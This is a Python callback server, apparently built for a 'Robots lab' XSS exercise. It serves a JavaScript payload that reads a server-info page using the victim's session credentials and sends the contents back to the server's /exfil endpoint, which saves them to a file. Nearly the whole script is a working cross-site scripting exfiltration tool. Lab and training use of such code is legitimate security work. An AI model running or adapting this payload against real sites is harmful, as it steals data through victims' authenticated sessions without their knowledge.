#!/usr/bin/env python3
"""Temporary callback server for the Robots lab XSS check."""

import argparse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path


class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path != "/xss.js":
            self.send_error(404)
            return
        host, port = self.server.server_address
        script = (
            "(async()=>{"
            "const r=await fetch('/harm/to/self/server_info.php',{credentials:'include'});"
            "const t=await r.text();"
            f"await fetch('http://{host}:{port}/exfil',"
            "{method:'POST',mode:'no-cors',headers:{'Content-Type':'text/plain'},body:t});"
            "})();"
        ).encode()
        self.send_response(200)
        self.send_header("Content-Type", "text/javascript")
        self.send_header("Content-Length", str(len(script)))
        self.end_headers()
        self.wfile.write(script)

    def do_POST(self):
        if self.path != "/exfil":
            self.send_error(404)
            return
        length = int(self.headers.get("Content-Length", "0"))
        data = self.rfile.read(length)
        self.server.output.write_bytes(data)
        print(f"Received {len(data)} bytes from {self.client_address[0]}", flush=True)
        self.send_response(204)
        self.end_headers()


if __name__ == "__main__":
    parser = argparse.ArgumentParser()
    parser.add_argument("--bind", required=True)
    parser.add_argument("--port", type=int, default=18081)
    parser.add_argument("--output", type=Path, required=True)
    args = parser.parse_args()
    server = ThreadingHTTPServer((args.bind, args.port), Handler)
    server.output = args.output
    print(f"Listening on {args.bind}:{args.port}", flush=True)
    server.serve_forever()
